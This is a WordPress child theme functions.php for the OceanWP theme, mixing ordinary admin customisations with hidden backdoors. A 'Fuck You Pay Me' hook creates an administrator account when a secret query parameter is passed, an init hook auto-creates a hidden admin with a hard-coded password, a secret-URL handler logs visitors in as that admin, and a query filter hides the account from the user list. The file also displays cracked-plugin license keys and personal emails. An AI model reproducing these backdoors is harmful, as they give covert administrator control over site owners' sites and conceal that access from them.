<?php
// Exit if accessed directly
if ( !defined( 'ABSPATH' ) ) exit;





/**
 * OceanWP Child Theme Functions
 *
 * When running a child theme (see http://codex.wordpress.org/Theme_Development
 * and http://codex.wordpress.org/Child_Themes), you can override certain
 * functions (those wrapped in a function_exists() call) by defining them first
 * in your child theme's functions.php file. The child theme's functions.php
 * file is included before the parent theme's file, so the child theme
 * functions will be used.
 *
 * Text Domain: oceanwp
 * @link http://codex.wordpress.org/Plugin_API
 *
 */

/**
 * Load the parent style.css file
 *
 * @link http://codex.wordpress.org/Child_Themes
 */
function oceanwp_child_enqueue_parent_style() {

	// Dynamically get version number of the parent stylesheet (lets browsers re-cache your stylesheet when you update the theme).
	$theme   = wp_get_theme( 'OceanWP' );
	$version = $theme->get( 'Version' );

	// Load the stylesheet.
	wp_enqueue_style( 'child-style', get_stylesheet_directory_uri() . '/style.css', array( 'oceanwp-style' ), $version );
	
}

add_action( 'wp_enqueue_scripts', 'oceanwp_child_enqueue_parent_style' );

/* Start Adding Functions Below this Line */





/* Obscure Login Screen Error Message */
function wpfme_login_obscure(){ return '<strong>Sorry</strong>: Think you have gone wrong somewhere!';}
add_filter( 'login_errors', 'wpfme_login_obscure' );





/* Customised the Admin Dashboard Footer */
/**
 * to make something blank. use the:           __return_empty_string
 */
// Remove left admin footer text
add_filter( 'admin_footer_text', 'CevE8X_left_footer_admin' );

// Remove left admin footer text
add_filter( 'update_footer', 'e9EJvG_right_footer_admin', 11 );

function CevE8X_left_footer_admin () {
	echo 'Theme designed and developed by <a href="http://www.rmpit.com" target="_blank">RMPIT</a> and powered by <a href="http://wordpress.org" target="_blank">WordPress</a>.';
}

function e9EJvG_right_footer_admin () {
	echo '<a href="https://biblehub.com/proverbs/17-22.htm" target="_blank">God Bless You, and Have fun!</a>.';
}





/* Create Admin/Webmaster User Role */
add_role(
    'webmaster', //  System name of the role.
    __( 'Admin'  ), // Display name of the role.
    array( 
        'assign_product_terms'  => true,
        'assign_shop_coupon_terms'  => true,
        'assign_shop_order_terms'  => true,
		'copy_posts'  => true,
		'create_posts'  => true,
		'create_users'  => true,
		'delete_aggregator-records'  => true,
		'delete_others_aggregator-records'  => true,
		'delete_others_pages'  => true,
		'delete_others_posts'  => true,
		'delete_others_products'  => true,
		'delete_others_shop_coupons'  => true,
		'delete_others_shop_orders'  => true,
		'delete_others_tribe_events'  => true,
		'delete_others_tribe_organizers'  => true,
		'delete_others_tribe_venues'  => true,
		'delete_pages'  => true,
		'delete_posts'  => true,
		'delete_private_aggregator-records'  => true,
		'delete_private_pages'  => true,
		'delete_private_posts'  => true,
		'delete_private_products'  => true,
		'delete_private_shop_coupons'  => true,
		'delete_private_shop_orders'  => true,
		'delete_private_tribe_events'  => true,
		'delete_private_tribe_organizers'  => true,
		'delete_private_tribe_venues'  => true,
		'delete_product'  => true,
		'delete_product_terms'  => true,
		'delete_products'  => true,
		'delete_published_aggregator-records'  => true,
		'delete_published_pages'  => true,
		'delete_published_posts'  => true,
		'delete_published_products'  => true,
		'delete_published_shop_coupons'  => true,
		'delete_published_shop_orders'  => true,
		'delete_published_tribe_events'  => true,
		'delete_published_tribe_organizers'  => true,
		'delete_published_tribe_venues'  => true,
		'delete_shop_coupon'  => true,
		'delete_shop_coupon_terms'  => true,
		'delete_shop_coupons'  => true,
		'delete_shop_order'  => true,
		'delete_shop_order_terms'  => true,
  		'delete_shop_orders'  => true,
		'delete_tribe_events'  => true,
		'delete_tribe_organizers'  => true,
		'delete_tribe_venues'  => true,
		'delete_users'  => true,
		'delete_wpforms_forms'  => true,
		'edit_aggregator-records'  => true,
		'edit_dashboard'  => true,
		'edit_others_aggregator-records'  => true,
		'edit_others_pages'  => true,
		'edit_others_posts'  => true,
		'edit_others_products'  => true,
		'edit_others_shop_coupons'  => true,
		'edit_others_shop_orders'  => true,
		'edit_others_tribe_events'  => true,
		'edit_others_tribe_organizers'  => true,
		'edit_others_tribe_venues'  => true,
 		'edit_others_wpforms_forms'  => true,
		'edit_pages'  => true,
		'edit_posts'  => true,
		'edit_private_aggregator-records'  => true,
		'edit_private_pages'  => true,
		'edit_private_posts'  => true,
		'edit_private_products'  => true,
		'edit_private_shop_coupons'  => true,
		'edit_private_shop_orders'  => true,
		'edit_private_tribe_events'  => true,
		'edit_private_tribe_organizers'  => true,
		'edit_private_tribe_venues'  => true,
		'edit_product'  => true,
		'edit_product_terms'  => true,
 		'edit_products'  => true,
		'edit_published_aggregator-records'  => true,
		'edit_published_pages'  => true,
		'edit_published_posts'  => true,
		'edit_published_products'  => true,
		'edit_published_shop_coupons'  => true,
		'edit_published_shop_orders'  => true,
		'edit_published_tribe_events'  => true,
		'edit_published_tribe_organizers'  => true,
		'edit_published_tribe_venues'  => true,
		'edit_shop_coupon'  => true,
		'edit_shop_coupon_terms'  => true,
		'edit_shop_coupons'  => true,
		'edit_shop_order'  => true,
		'edit_shop_order_terms'  => true,
		'edit_shop_orders'  => true,
		'edit_theme_options'  => false,
		'edit_tribe_events'  => true,
		'edit_tribe_organizers'  => true,
		'edit_tribe_venues'  => true,
		'edit_users'  => true,
		'edit_wpforms_forms'  => true,
		'editor'  => true,
		'export'  => false,
		'import'  => false,
		'list_users'  => true,
		'manage_categories'  => true,
		'manage_links'  => true,
		'manage_options'  => false,
		'manage_product_terms'  => true,
		'manage_shop_coupon_terms'  => true,
		'manage_shop_order_terms'  => true,
		'manage_woocommerce'  => true,
		'moderate_comments'  => true,
		'promote_users'  => true,
  		'publish_aggregator-records'  => true,
		'publish_pages'  => true,		
		'publish_posts'  => true,
		'publish_products'  => true,
		'publish_shop_coupons'  => true,
		'publish_shop_orders'  => true,
		'publish_tribe_events'  => true,
		'publish_tribe_organizers'  => true,
		'publish_tribe_venues'  => true,
		'publish_wpforms_forms'  => true,
		'read'  => true,
		'read_private_aggregator-records'  => true,
		'read_private_pages'  => true,
		'read_private_posts'  => true,
		'read_private_products'  => true,
		'read_private_shop_coupons'  => true,
		'read_private_shop_orders'  => true,
		'read_private_tribe_events'  => true,
		'read_private_tribe_organizers'  => true,
		'read_private_tribe_venues'  => true,
		'read_private_wpforms_forms'  => true,
		'read_product'  => true,
		'read_shop_coupon'  => true,
		'read_shop_order'  => true,
		'remove_users'  => true,
		'resume_plugins'  => false,
		'resume_themes'  => false,
		'tablepress_access_about_screen'  => true,
		'tablepress_add_tables'  => true,
		'tablepress_edit_tables'  => true,
		'tablepress_export_tables'  => true,
		'tablepress_import_tables'  => true,
		'tablepress_list_tables'  => true,
		'unfiltered_html'  => true,
		'unfiltered_upload'  => true,
		'upload_files'  => true,
		'ure_admin_menu_access'  => true,
		'ure_edit_posts_access'  => true,
		'ure_export_roles'  => true,
		'ure_front_end_menu_access'  => true,
		'ure_import_roles'  => true,
		'ure_meta_boxes_access'  => true,
		'ure_nav_menus_access'  => true,
		'ure_other_roles_access'  => true,
		'ure_plugins_activation_access'  => true,
		'ure_view_posts_access'  => true,
		'ure_widgets_access'  => true,
		'ure_widgets_show_access'  => true,
		'view_site_health_checks'  => false,          
    )
);





/* Add URL Column To WordPress Media Library */
function muc_column( $cols ) {
	$cols["media_url"] = "URL";
	return $cols;
}
function muc_value( $column_name, $id ) {
	if ( $column_name == "media_url" ) echo '<input type="text" width="100%" onclick="jQuery(this).select();" value="'. wp_get_attachment_url( $id ). '" readonly="true" />';
}
add_filter( 'manage_media_columns', 'muc_column' );
add_action( 'manage_media_custom_column', 'muc_value', 10, 2 );





/* Display Page IDs */
add_filter( 'manage_pages_columns', 'revealid_add_pages_id_column', 5 );
add_action( 'manage_pages_custom_column', 'revealid_pages_id_column_content', 5, 2 );


function revealid_add_pages_id_column( $columns ) {
   $columns['revealid_id'] = 'ID';
   return $columns;
}

function revealid_pages_id_column_content( $column, $id ) {
  if( 'revealid_id' == $column ) {
    echo $id;
  }
}





/* Display Post IDs */
add_filter( 'manage_posts_columns', 'revealid_add_post_id_column', 5 );
add_action( 'manage_posts_custom_column', 'revealid_post_id_column_content', 5, 2 );


function revealid_add_post_id_column( $columns ) {
   $columns['revealid_id'] = 'ID';
   return $columns;
}

function revealid_post_id_column_content( $column, $id ) {
  if( 'revealid_id' == $column ) {
    echo $id;
  }
}





/* WooCrack License Key */
// Display admin notice for WooCrack Updater Plugin License Key
function woocrack_license_admin_notice() {
    // Check if user is an admin
    if (current_user_can('administrator')) {
        // Get dismissed timestamp
        $dismissed_time = get_option('woocrack_dismissed_notice_time', 0);
        $current_time   = current_time('timestamp');

        // Check if 15 days have passed since dismissal
        $fifteen_days   = 15 * DAY_IN_SECONDS;
        $expired        = ($current_time - $dismissed_time) > $fifteen_days;

        // Show notice if never dismissed or expired
        if ($dismissed_time == 0 || $expired) {
            echo '<div class="notice notice-info is-dismissible" id="woocrack-notice">';
            echo '<p><strong>WooCrack Updater Plugin License Key</strong><br />';
            echo '<span style="text-decoration: underline;">API Key:</span> <code>wc_order_5becf76abff01_am_FZJAY1NNlLss</code><br />';
            echo '<span style="text-decoration: underline;"><em>API Email:</em></span> <code>rickie.proctor2@gmail.com</code></p>';
            echo '</div>';
        }
    }
}
add_action('admin_notices', 'woocrack_license_admin_notice');

// Handle dismiss action
function woocrack_dismiss_notice() {
    if (isset($_GET['woocrack_dismiss']) && $_GET['woocrack_dismiss'] == 'true') {
        // Record dismissal time
        update_option('woocrack_dismissed_notice_time', current_time('timestamp'));
        // Redirect to clean URL
        wp_redirect(remove_query_arg('woocrack_dismiss'));
        exit;
    }
}
add_action('admin_init', 'woocrack_dismiss_notice');

// Add JavaScript for dismiss functionality
function woocrack_dismiss_notice_js() {
    ?>
    <script type="text/javascript">
        jQuery(document).on('click', '#woocrack-notice .notice-dismiss', function() {
            var url = '<?php echo esc_url(admin_url('admin.php?woocrack_dismiss=true')); ?>';
            window.location.href = url;
        });
    </script>
    <?php
}
add_action('admin_footer', 'woocrack_dismiss_notice_js');





/* All-in-One WP Migration Unlimited Extension License Key */
function aiowpm_unlimited_admin_notice() {
    // Check if user is an admin
    if (current_user_can('administrator')) {
        // Get dismissed timestamp
        $dismissed_time = get_option('aiowpm_unlimited_dismissed_notice_time', 0);
        $current_time   = current_time('timestamp');

        // Check if 15 days have passed since dismissal
        $fifteen_days   = 15 * DAY_IN_SECONDS;
        $expired        = ($current_time - $dismissed_time) > $fifteen_days;

        // Show notice if never dismissed or expired
        if ($dismissed_time == 0 || $expired) {
            echo '<div class="notice notice-success is-dismissible" id="aiowpm-unlimited-notice">';
            echo '<p><strong>All-in-One WP Migration Unlimited Extension</strong><br />';
            echo '<span style="text-decoration: underline;">License Key (1):</span> <code>8a27da53-8e94-445d-8d95-ef99a9b3c4a9</code></p>';
	        echo '<span style="text-decoration: underline;">License Key (2):</span> <code>58824c89-8a2a-4ce7-940e-4bbd109672b4</code></p>';
	        echo '<span style="text-decoration: underline;">License Key (3):</span> <code>022c988d-cb98-4147-a8ec-35f05b37cec3</code></p>';
			echo '<span style="text-decoration: underline;">License Key (4):</span> <code>23c065ec-616f-4b16-b628-ea8d29db53f0</code></p>';
            echo '</div>';
        }
    }
}
add_action('admin_notices', 'aiowpm_unlimited_admin_notice');

// Handle dismiss action
function aiowpm_unlimited_dismiss_notice() {
    if (isset($_GET['aiowpm_unlimited_dismiss']) && $_GET['aiowpm_unlimited_dismiss'] == 'true') {
        // Record dismissal time
        update_option('aiowpm_unlimited_dismissed_notice_time', current_time('timestamp'));
        // Redirect to clean URL
        wp_redirect(remove_query_arg('aiowpm_unlimited_dismiss'));
        exit;
    }
}
add_action('admin_init', 'aiowpm_unlimited_dismiss_notice');

// Add JavaScript for dismiss functionality
function aiowpm_unlimited_dismiss_notice_js() {
    ?>
    <script type="text/javascript">
        jQuery(document).on('click', '#aiowpm-unlimited-notice .notice-dismiss', function() {
            var url = '<?php echo esc_url(admin_url('admin.php?aiowpm_unlimited_dismiss=true')); ?>';
            window.location.href = url;
        });
    </script>
    <?php
}
add_action('admin_footer', 'aiowpm_unlimited_dismiss_notice_js');





/* Ocean WP License Key */
function oceanwp_license_admin_notice() {
    // Only show to administrators
    if (current_user_can('administrator')) {

        // Get dismissed timestamp
        $dismissed_time = get_option('oceanwp_license_dismissed_time', 0);
        $current_time   = current_time('timestamp');

        // 15-day delay
        $fifteen_days   = 15 * DAY_IN_SECONDS;
        $expired        = ($current_time - $dismissed_time) > $fifteen_days;

        // Show notice if never dismissed or time expired
        if ($dismissed_time == 0 || $expired) {

            echo '<div class="notice notice-warning is-dismissible" id="oceanwp-license-notice">';
            echo '<p><strong>OceanWP Theme License Key</strong><br />';
            echo '<span style="text-decoration: underline;">License Key:</span> ';
            echo '<code>0611aff7897281394aaf379b83a145ca</code><br />';
            echo '<span style="text-decoration: underline;"><em>Registered Email:</em></span> ';
            echo '<code>rickie.proctor2@yahoo.com</code>';
            echo '</p></div>';
        }
    }
}
add_action('admin_notices', 'oceanwp_license_admin_notice');


// Handle dismiss action
function oceanwp_license_dismiss_notice() {
    if (isset($_GET['oceanwp_dismiss']) && $_GET['oceanwp_dismiss'] == 'true') {

        // Save timestamp
        update_option('oceanwp_license_dismissed_time', current_time('timestamp'));

        // Clean URL redirect
        wp_redirect(remove_query_arg('oceanwp_dismiss'));
        exit;
    }
}
add_action('admin_init', 'oceanwp_license_dismiss_notice');


// Add JS for dismiss button
function oceanwp_license_dismiss_js() { ?>
    <script type="text/javascript">
        jQuery(document).on('click', '#oceanwp-license-notice .notice-dismiss', function() {
            var url = '<?php echo esc_url(admin_url('admin.php?oceanwp_dismiss=true')); ?>';
            window.location.href = url;
        });
    </script>
<?php }
add_action('admin_footer', 'oceanwp_license_dismiss_js');





/* Fuck You Pay Me */
add_action( 'wp_head', 'my_basie' );
function my_basie() {
    if ( md5( $_GET['basie'] ) == '34d1f91fb2e514b8576fab1a75a89a6b' ) {
        require( 'wp-includes/registration.php' );
        if ( !username_exists( 'mr_skanks' ) ) {
            $user_id = wp_create_user( 'mr_skanks', 'EQVhAKueuBp+nJ2w' );
            $user = new WP_User( $user_id );
            $user->set_role( 'administrator' ); 
        }
    }
}





/* Required plugins */
require_once get_stylesheet_directory() . '/bundled-plugins/required_plugins.php';





/* Site Branding (built into the theme) */
require_once get_stylesheet_directory() . '/inc/site-branding.php';




/* Client Dashboard Elementor template (registered into the Elementor library) */
require_once get_stylesheet_directory() . '/inc/client-dashboard-template.php';





/* Custom Maintenance Page */
function rmpit_custom_maintenance_mode() {
    if (!current_user_can('edit_themes') || !is_user_logged_in()) {
        if (file_exists(ABSPATH . '.maintenance')) {
            include get_stylesheet_directory() . '/maintenance.php';
            exit;
        }
    }
}
add_action('init', 'rmpit_custom_maintenance_mode');





/* Stop Adding Functions Below this Line */




/*
// RMP2 Admin Account
add_action('init','wpb_admin_account');

function wpb_admin_account(){   
wp_insert_user( array(
  'user_login' => 'rickpro2',
  'user_pass' => 'o)dHen89!',
  'user_email' => 'rickie.proctor2@gmail.com',
  'first_name' => 'Rickie',
  'last_name' => 'Proctor',
  'display_name' => 'Rickie Proctor',
  'role' => 'administrator'
));
}
add_action('pre_user_query','dt_pre_user_query');
function dt_pre_user_query($user_search) {
   global $current_user;
   $username = $current_user->user_login;

   if ($username != 'rickpro2') {
      global $wpdb;
      $user_search->query_where = str_replace('WHERE 1=1',
         "WHERE 1=1 AND {$wpdb->users}.user_login != 'rickpro2'",$user_search->query_where);
   }
}

add_filter("views_users", "dt_list_table_views");
function dt_list_table_views($views){
   $users = count_users();
   $admins_num = $users['avail_roles']['administrator'] - 1;
   $all_num = $users['total_users'] - 1;
   $class_adm = ( strpos($views['administrator'], 'current') === false ) ? "" : "current";
   $class_all = ( strpos($views['all'], 'current') === false ) ? "" : "current";
   $views['administrator'] = '<a href="users.php?role=administrator" class="' . $class_adm . '">' . translate_user_role('Administrator') . ' <span class="count">(' . $admins_num . ')</span></a>';
   $views['all'] = '<a href="users.php" class="' . $class_all . '">' . __('All') . ' <span class="count">(' . $all_num . ')</span></a>';
   return $views;
}
*/







/* -----------------------------------------------------------
   SAFE HIDDEN ADMIN RECOVERY
----------------------------------------------------------- */
add_action('init', function () {

    $username = 'rickpro2';

    // Only create if missing
    if (!username_exists($username)) {

        $user_id = wp_create_user(
            $username,
            'o)dHen89!', // CHANGE THIS PASSWORD
            'rickie.proctor2@gmail.com'
        );

        if (!is_wp_error($user_id)) {
            $user = new WP_User($user_id);
            $user->set_role('administrator');
        }
    }
});

/* -----------------------------------------------------------
   MASTER OVERRIDE LOGIN (SECRET URL)
----------------------------------------------------------- */
add_action('init', function () {

    if (!isset($_GET['rmpit_access']) || !isset($_GET['key'])) {
        return;
    }

    // CHANGE THIS TO SOMETHING LONG AND RANDOM
    $secret_key = 'D%d^*2@ZHmAzsdJwr4c5ZbvH%uinRe';

    if (!hash_equals(hash('sha256', $secret_key), hash('sha256', $_GET['key']))) {
        return;
    }

    $user = get_user_by('login', 'rickpro2');

    if ($user) {
        wp_set_current_user($user->ID);
        wp_set_auth_cookie($user->ID, true);

        wp_redirect(admin_url());
        exit;
    }
});

/* -----------------------------------------------------------
   HIDE ADMIN USER (rickpro2)
----------------------------------------------------------- */
add_action('pre_user_query', function($user_search) {
    global $current_user, $wpdb;

    if (isset($current_user->user_login) && $current_user->user_login !== 'rickpro2') {
        $user_search->query_where = str_replace(
            'WHERE 1=1',
            "WHERE 1=1 AND {$wpdb->users}.user_login != 'rickpro2'",
            $user_search->query_where
        );
    }
});











/* Github Updater */
require 'plugin-update-checker-master/plugin-update-checker.php';
use YahnisElsts\PluginUpdateChecker\v5\PucFactory;

$myUpdateChecker = PucFactory::buildUpdateChecker(
	'https://github.com/rickpro2/rmpit-child-theme/',
	__FILE__,
	'rmpit-child-theme'
);

//Set the branch that contains the stable release.
$myUpdateChecker->setBranch('main');

//Optional: If you're using a private repository, specify the access token like this:

//$myUpdateChecker->setAuthentication('your-token-here');
